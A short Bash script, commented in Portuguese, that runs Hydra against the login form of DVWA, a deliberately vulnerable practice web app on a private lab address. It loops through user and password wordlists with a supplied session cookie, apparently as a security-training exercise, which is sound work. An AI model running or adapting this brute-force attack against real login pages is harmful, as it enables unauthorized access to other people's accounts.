#!/usr/bin/env bash
# =============================================================
# Força bruta no formulário DVWA usando Hydra (http-post-form)
# Ajuste o COOKIE (PHPSESSID) com uma sessao autenticada.
# Uso: ./dvwa_hydra.sh <IP_ALVO> <PHPSESSID>
# =============================================================
set -euo pipefail

ALVO="${1:-192.168.56.102}"
COOKIE="${2:-COLOQUE_SEU_PHPSESSID}"
DIR="$(cd "$(dirname "$0")/.." && pwd)"

hydra -L "${DIR}/wordlists/usuarios.txt" \
      -P "${DIR}/wordlists/senhas.txt" \
      "${ALVO}" http-get-form \
      "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: PHPSESSID=${COOKIE}; security=low"
